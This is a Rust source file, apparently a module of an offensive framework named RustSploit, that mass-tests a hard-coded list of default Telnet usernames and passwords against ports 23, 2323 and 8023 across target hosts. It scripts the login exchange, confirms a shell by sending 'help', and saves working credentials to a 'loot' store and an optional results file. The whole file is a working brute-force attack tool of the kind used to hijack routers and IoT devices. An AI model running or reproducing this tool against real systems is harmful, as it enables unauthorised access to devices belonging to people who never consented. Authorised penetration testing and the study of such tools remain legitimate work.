use anyhow::{Context, Result};
use std::net::SocketAddr;
use std::time::{Duration, Instant};
use tokio::io::{AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::time::timeout;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::{cfg_prompt_int_range, cfg_prompt_output_file, cfg_prompt_yes_no};

use colored::Colorize;

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "Telnet Hose (Mass Default Credential Check)".to_string(),
        description: "Rapidly tests default credentials against Telnet services across large IP ranges. Supports mass scanning with concurrent connections and multiple default port checks.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(23),
    }
}

// Top 3 Telnet Ports
const TELNET_PORTS: &[u16] = &[23, 2323, 8023];

// Default Credentials (user, pass) tuples
const TOP_CREDENTIALS: &[(&str, &str)] = &[
    ("root", "root"),
    ("root", "admin"),
    ("root", "user"),
    ("root", "1234"),
    ("root", "123456"),
    ("root", "password"),
    ("root", "password123"),
    ("root", "default"),
    ("root", "support"),
    ("root", "guest"),
    ("root", ""),
    ("admin", "root"),
    ("admin", "admin"),
    ("admin", "user"),
    ("admin", "1234"),
    ("admin", "123456"),
    ("admin", "password"),
    ("admin", "password123"),
    ("admin", "default"),
    ("admin", "support"),
    ("admin", "guest"),
    ("admin", ""),
    ("user", "root"),
    ("user", "admin"),
    ("user", "user"),
    ("user", "1234"),
    ("user", "123456"),
    ("user", "password"),
    ("user", "password123"),
    ("user", "default"),
    ("user", "support"),
    ("user", "guest"),
    ("user", ""),
    ("support", "root"),
    ("support", "admin"),
    ("support", "user"),
    ("support", "1234"),
    ("support", "123456"),
    ("support", "password"),
    ("support", "password123"),
    ("support", "default"),
    ("support", "support"),
    ("support", "guest"),
    ("support", ""),
    ("guest", "root"),
    ("guest", "admin"),
    ("guest", "user"),
    ("guest", "1234"),
    ("guest", "123456"),
    ("guest", "password"),
    ("guest", "password123"),
    ("guest", "default"),
    ("guest", "support"),
    ("guest", "guest"),
    ("guest", ""),
    ("1234", "1234"),
];

// Keywords to match in help output (must match at least 2)
const HELP_KEYWORDS: &[&str] = &[
    "show", "user", "system", "help", "exit", "quit", "logout", "enable", "config", "command",
    "menu", "admin",
];

// Internal Logic Defaults (user-configurable via prompts)
const DEFAULT_CONNECT_TIMEOUT_MS: u64 = 2000;
const DEFAULT_LOGIN_TIMEOUT_MS: u64 = 6000; // Total time for a login attempt

#[derive(Debug, PartialEq, Clone, Copy)]
enum TelnetState {
    WaitingForBanner,
    SendingUsername,
    WaitingForPasswordPrompt,
    SendingPassword,
    WaitingForResult,
    SendingHelp,
    WaitingForHelpResponse,
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("telnet_hose requires a single-host target")?;
    // The scheduler hands us one host per call. We try every (port, cred)
    // pair against this single host and emit findings on first success.
    let host = host_only(target);
    let port_override = explicit_port(target);
    let mut outcome = ModuleOutcome::ok();

    let ports: Vec<u16> = match port_override {
        Some(p) => vec![p],
        None => TELNET_PORTS.to_vec(),
    };

    if !crate::utils::is_batch_mode() {
        crate::mprintln!(
            "{}",
            format!(
                "[*] Telnet hose vs {} on {} port(s) × {} default cred pair(s)",
                host,
                ports.len(),
                TOP_CREDENTIALS.len()
            )
            .cyan()
        );
    }

    // Range-clamped i64 prompts converted without truncating `as` casts;
    // the fallback is the prompt default (unreachable while clamped).
    let connect_timeout_ms: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "connect_timeout",
            "Connect timeout (ms)",
            i64::try_from(DEFAULT_CONNECT_TIMEOUT_MS).unwrap_or(2000),
            100,
            30000,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!(
                "connect_timeout out of range ({e}); using {DEFAULT_CONNECT_TIMEOUT_MS}"
            );
            DEFAULT_CONNECT_TIMEOUT_MS
        }
    };
    let login_timeout_ms: u64 = match u64::try_from(
        cfg_prompt_int_range(
            "login_timeout",
            "Login timeout (ms)",
            i64::try_from(DEFAULT_LOGIN_TIMEOUT_MS).unwrap_or(6000),
            500,
            60000,
        )
        .await?,
    ) {
        Ok(n) => n,
        Err(e) => {
            tracing::warn!("login_timeout out of range ({e}); using {DEFAULT_LOGIN_TIMEOUT_MS}");
            DEFAULT_LOGIN_TIMEOUT_MS
        }
    };
    let connect_timeout = Duration::from_millis(connect_timeout_ms);
    let login_timeout = Duration::from_millis(login_timeout_ms);

    let mut found_any = false;
    // Every credential found during this run, for the optional results dump.
    let mut found_creds: Vec<(String, u16, String, String)> = Vec::new();
    for &port in &ports {
        // A bare IPv6 literal (`::1`) would form the unparseable `::1:23` and then
        // fail DNS too — bracket colon-containing hosts before resolving.
        let host_hp = if host.contains(':') && !host.starts_with('[') {
            format!("[{}]:{}", host, port)
        } else {
            crate::utils::network::format_host_port(&host, port)
        };
        let socket: SocketAddr = match host_hp.parse() {
            Ok(sa) => sa,
            Err(e) => {
                tracing::debug!("parse socket addr failed: {e}");
                let lookup = host_hp.clone();
                match tokio::net::lookup_host(&lookup).await {
                    Ok(mut iter) => match iter.next() {
                        Some(sa) => sa,
                        None => continue,
                    },
                    Err(e) => {
                        tracing::debug!("DNS lookup failed: {e}");
                        continue;
                    }
                }
            }
        };

        // Quick TCP precheck so we don't iterate 55 cred pairs against a
        // closed port.
        if !crate::utils::tcp_port_open(socket.ip(), socket.port(), connect_timeout).await {
            continue;
        }

        for (user, pass) in TOP_CREDENTIALS {
            match try_telnet_login_hose(&socket, user, pass, connect_timeout, login_timeout).await {
                Ok(true) => {
                    crate::mprintln!(
                        "{}",
                        format!(
                            "[+] valid telnet creds for {} @ {}:{} (password redacted)",
                            user, host, port
                        )
                        .green()
                        .bold()
                    );
                    let payload = serde_json::json!({
                        "service": "telnet",
                        "host": host,
                        "port": port,
                        "username": user,
                        "password": pass,
                    });
                    match crate::loot::store_loot(
                        &host,
                        "credential",
                        &format!("telnet {}:{}@{}:{}", user, pass, host, port),
                        serde_json::to_string(&payload)
                            .unwrap_or_else(|e| {
                                tracing::warn!("JSON serialization failed: {e}");
                                String::new()
                            })
                            .as_bytes(),
                        "creds/generic/telnet_hose",
                    )
                    .await
                    {
                        Some(id) => crate::mprintln!("    loot id: {}", id.dimmed()),
                        None => {
                            crate::meprintln!("[!] Failed to persist credential to loot store")
                        }
                    }
                    crate::workspace::track_service(&host, port, "tcp", "telnet", None).await;
                    outcome.findings.push(Finding {
                        target: host.clone(),
                        kind: FindingKind::Credential,
                        message: format!("telnet login valid for {} @ {}:{}", user, host, port),
                        // Finding data must not carry the plaintext secret;
                        // the loot payload above is the credential store copy.
                        data: Some(serde_json::json!({
                            "service": "telnet",
                            "host": host,
                            "port": port,
                            "username": user,
                            "password": "[redacted]",
                        })),
                    });
                    found_any = true;
                    found_creds.push((host.clone(), port, user.to_string(), pass.to_string()));
                    break;
                }
                Ok(false) => continue,
                Err(e) => {
                    tracing::debug!(host = %host, port, "telnet login attempt errored: {e:#}");
                    continue;
                }
            }
        }
        if found_any {
            break;
        }
    }

    // Optional: prompt to dump matched creds to a file (operator-driven,
    // cached across hosts in batch mode). Prompt/open failures are logged,
    // never silently swallowed — the old `if let Ok(path)` let-chain dropped
    // a failed prompt on the floor with no diagnostic.
    if found_any && !crate::utils::is_batch_mode() {
        let want_file = match cfg_prompt_yes_no(
            "save_results",
            "Save successful credentials to a file?",
            false,
        )
        .await
        {
            Ok(v) => v,
            Err(e) => {
                tracing::debug!("save_results prompt failed: {e}");
                false
            }
        };
        if want_file {
            match cfg_prompt_output_file("output_file", "Output path", "telnet_hose_results.txt")
                .await
            {
                Ok(path) => {
                    // Write the results the operator asked for (0600, current dir).
                    use std::io::Write;
                    use std::os::unix::fs::OpenOptionsExt;
                    use std::os::unix::fs::PermissionsExt;
                    let mut opts = std::fs::OpenOptions::new();
                    opts.write(true).create(true).truncate(true).mode(0o600);
                    match opts.open(&path) {
                        Ok(mut file) => {
                            // mode(0o600) only applies at creation; tighten an
                            // existing file too.
                            if let Err(e) =
                                file.set_permissions(std::fs::Permissions::from_mode(0o600))
                            {
                                crate::meprintln!(
                                    "[!] could not tighten output file permissions to 0600: {e}"
                                );
                            }
                            for (host, port, user, pass) in &found_creds {
                                if let Err(e) =
                                    writeln!(file, "{}:{} {}:{}", host, port, user, pass)
                                {
                                    crate::meprintln!("[!] Write to '{}' failed: {}", path, e);
                                }
                            }
                            crate::mprintln!(
                                "{}",
                                format!("[+] {} result(s) saved to '{}'", found_creds.len(), path)
                                    .green()
                            );
                        }
                        Err(e) => {
                            crate::meprintln!("[!] Could not open '{}': {}", path, e);
                        }
                    }
                }
                Err(e) => {
                    crate::meprintln!("[!] Could not resolve an output path: {e:#}");
                }
            }
        }
    }

    Ok(outcome)
}

fn host_only(t: &str) -> String {
    if let Some(s) = t.strip_prefix('[')
        && let Some(end) = s.find(']')
    {
        return s[..end].to_string();
    }
    if let Some((before, after)) = t.rsplit_once(':')
        && after.chars().all(|c| c.is_ascii_digit())
    {
        return before.to_string();
    }
    t.to_string()
}

fn explicit_port(t: &str) -> Option<u16> {
    if let Some(s) = t.strip_prefix('[')
        && let Some(end) = s.find(']')
    {
        return s[end + 1..].strip_prefix(':').and_then(|p| p.parse().ok());
    }
    if let Some((_, after)) = t.rsplit_once(':') {
        return after.parse().ok();
    }
    None
}

// Simplified & Optimized Telnet Login for Hose
// Wrapper for retry logic
/// Public wrapper for sibling modules (e.g. `telnet_bruteforce`) that want
/// to run a single login attempt without re-implementing the IAC state
/// machine. The two-attempt retry is preserved.
pub(crate) async fn try_login(
    socket: &SocketAddr,
    username: &str,
    password: &str,
    connect_timeout: Duration,
    login_timeout: Duration,
) -> Result<bool> {
    // CRLF injection guard: credentials are written as bare protocol lines.
    if username.contains(['\r', '\n']) || password.contains(['\r', '\n']) {
        anyhow::bail!("credential contains CR/LF — rejected (protocol injection guard)");
    }
    try_telnet_login_hose(socket, username, password, connect_timeout, login_timeout).await
}

async fn try_telnet_login_hose(
    socket: &SocketAddr,
    username: &str,
    password: &str,
    connect_timeout: Duration,
    login_timeout: Duration,
) -> Result<bool> {
    // Attempt 1: Standard (try to detect, fallback to User+Pass)
    let (success, banner_seen) = do_telnet_session(
        socket,
        username,
        password,
        false,
        connect_timeout,
        login_timeout,
    )
    .await?;
    if success {
        return Ok(true);
    }

    // If we failed AND never saw a proper banner (blind/silence), retry with Password Only
    if !banner_seen {
        // Attempt 2: Blind Password Only
        let (success_retry, _) = do_telnet_session(
            socket,
            username,
            password,
            true,
            connect_timeout,
            login_timeout,
        )
        .await?;
        if success_retry {
            return Ok(true);
        }
    }

    Ok(false)
}

// Inner session logic
async fn do_telnet_session(
    socket: &SocketAddr,
    username: &str,
    password: &str,
    force_password_only: bool,
    connect_timeout: Duration,
    login_timeout: Duration,
) -> Result<(bool, bool)> {
    // returns (success, banner_detected)

    let stream = match crate::utils::network::tcp_connect_addr(*socket, connect_timeout).await {
        Ok(s) => s,
        // A transport failure is not an auth verdict — surface it as an error
        // so the engine retries and reports it instead of typing every
        // credential as definitively rejected.
        Err(e) => {
            return Err(anyhow::anyhow!("telnet connect to {socket} failed: {e}"));
        }
    };

    let (reader, mut writer) = tokio::io::split(stream);
    let mut reader = BufReader::new(reader);
    let mut buf = [0u8; 1024];

    // State Machine
    let mut state = TelnetState::WaitingForBanner;
    let start = Instant::now();
    let max_duration = login_timeout;
    let mut banner_detected = false;

    while start.elapsed() < max_duration {
        // Simple Read with Timeout
        let read_future = reader.read(&mut buf);
        let n = match timeout(Duration::from_millis(1500), read_future).await {
            // EOF / read error: no rejection was observed, so this is a
            // transport outcome (server closed, throttled, or reset) — not a
            // definitive wrong-credential verdict.
            Ok(Ok(0)) => {
                return Err(anyhow::anyhow!(
                    "telnet: connection closed by peer before a reply (EOF)"
                ));
            }
            Ok(Ok(n)) => n,
            Ok(Err(e)) => {
                tracing::debug!("telnet read error: {e}");
                return Err(anyhow::anyhow!("telnet read error: {e}"));
            }
            Err(e) => {
                tracing::debug!("timeout: {e}");
                // Read Timeout logic

                // If waiting for banner and timed out -> No Banner Detected
                if state == TelnetState::WaitingForBanner {
                    // Decide action based on mode
                    if force_password_only {
                        state = TelnetState::SendingPassword;
                    } else {
                        state = TelnetState::SendingUsername;
                    }
                    continue;
                }

                if state == TelnetState::WaitingForResult
                    || state == TelnetState::WaitingForHelpResponse
                {
                    // Timeout waiting for result/help is INCONCLUSIVE (slow
                    // device, throttling, dropped line) — not a definitive
                    // rejection. Surface it as an error so the caller retries
                    // instead of typing the credential as wrong.
                    return Err(anyhow::anyhow!(
                        "telnet: timed out waiting for login result — inconclusive"
                    ));
                }

                continue;
            }
        };

        // Strip Telnet IAC (Interpret As Command) sequences per RFC 854.
        // Telnet servers intersperse binary option negotiation (0xFF followed
        // by 1 or 2 bytes) with login banner text. from_utf8_lossy mangles
        // these into replacement characters, breaking pattern matching.
        let cleaned: Vec<u8> = {
            let mut out = Vec::with_capacity(n);
            let mut i = 0;
            while i < n {
                if buf[i] == 0xFF && i + 1 < n {
                    // IAC + command byte; skip 2 bytes for SB (subnegotiation
                    // begin), else skip 2 bytes (command + option).
                    i += 1; // skip IAC
                    let cmd = buf[i];
                    i += 1; // skip command
                    if cmd == 0xFA {
                        // SB (subnegotiation begin)
                        // Skip until IAC SE (0xFF 0xF0) or end of buffer
                        while i + 1 < n {
                            if buf[i] == 0xFF && buf[i + 1] == 0xF0 {
                                i += 2;
                                break;
                            }
                            i += 1;
                        }
                    }
                } else {
                    out.push(buf[i]);
                    i += 1;
                }
            }
            out
        };
        let s = String::from_utf8_lossy(&cleaned);
        let lower = s.to_lowercase();

        // Handle current state
        match state {
            TelnetState::WaitingForBanner => {
                if lower.contains("pass") || lower.contains("word") {
                    banner_detected = true;
                    state = TelnetState::SendingPassword;
                } else if lower.contains("login")
                    || lower.contains("user")
                    || lower.contains("name")
                {
                    banner_detected = true;
                    state = TelnetState::SendingUsername;
                }
            }
            TelnetState::SendingUsername
                // Should not happen here if we just transitioned,
                // but if we are reading response after sending user:
                if lower.contains("pass") || lower.contains("word") => {
                    state = TelnetState::SendingPassword;
            }
            TelnetState::WaitingForPasswordPrompt
                if lower.contains("pass") || lower.contains("word") => {
                    state = TelnetState::SendingPassword;
            }
            TelnetState::WaitingForResult => {
                if lower.contains("incorrect")
                    || lower.contains("fail")
                    || lower.contains("denied")
                    || lower.contains("error")
                {
                    return Ok((false, banner_detected));
                }

                if lower.contains('#')
                    || lower.contains('$')
                    || (lower.contains('>') && !lower.contains(">>"))
                    || lower.contains("welcome")
                {
                    state = TelnetState::SendingHelp;
                }
            }
            TelnetState::WaitingForHelpResponse => {
                let mut match_count = 0;
                for kw in HELP_KEYWORDS {
                    if lower.contains(kw) {
                        match_count += 1;
                    }
                }
                if match_count >= 2 {
                    return Ok((true, banner_detected));
                }
            }
            _ => {}
        }

        // Perform Writes if needed
        match state {
            TelnetState::SendingUsername => {
                if let Err(e) = writer
                    .write_all(format!("{}\r\n", username).as_bytes())
                    .await
                {
                    crate::meprintln!("[!] Username write error: {}", e);
                    return Err(anyhow::anyhow!("telnet username write error: {e}"));
                }
                tokio::time::sleep(Duration::from_secs(2)).await;
                state = TelnetState::WaitingForPasswordPrompt;
            }
            TelnetState::SendingPassword => {
                if let Err(e) = writer
                    .write_all(format!("{}\r\n", password).as_bytes())
                    .await
                {
                    crate::meprintln!("[!] Password write error: {}", e);
                    return Err(anyhow::anyhow!("telnet password write error: {e}"));
                }
                state = TelnetState::WaitingForResult;
            }
            TelnetState::SendingHelp => {
                if let Err(e) = writer.write_all(b"help\r\n").await {
                    // A failed write is NOT evidence of a working session — the
                    // sibling arms below correctly return `false` here.
                    crate::meprintln!("[!] Help write error: {}", e);
                    return Ok((false, banner_detected));
                }
                state = TelnetState::WaitingForHelpResponse;
            }
            _ => {}
        }
    }

    // Ran out of `login_timeout` without a conclusion: transport/timeout, not
    // an observed rejection.
    Err(anyhow::anyhow!(
        "telnet login attempt against {socket} timed out after {:?} without a reply",
        max_duration
    ))
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/telnet_hose",
    native
);
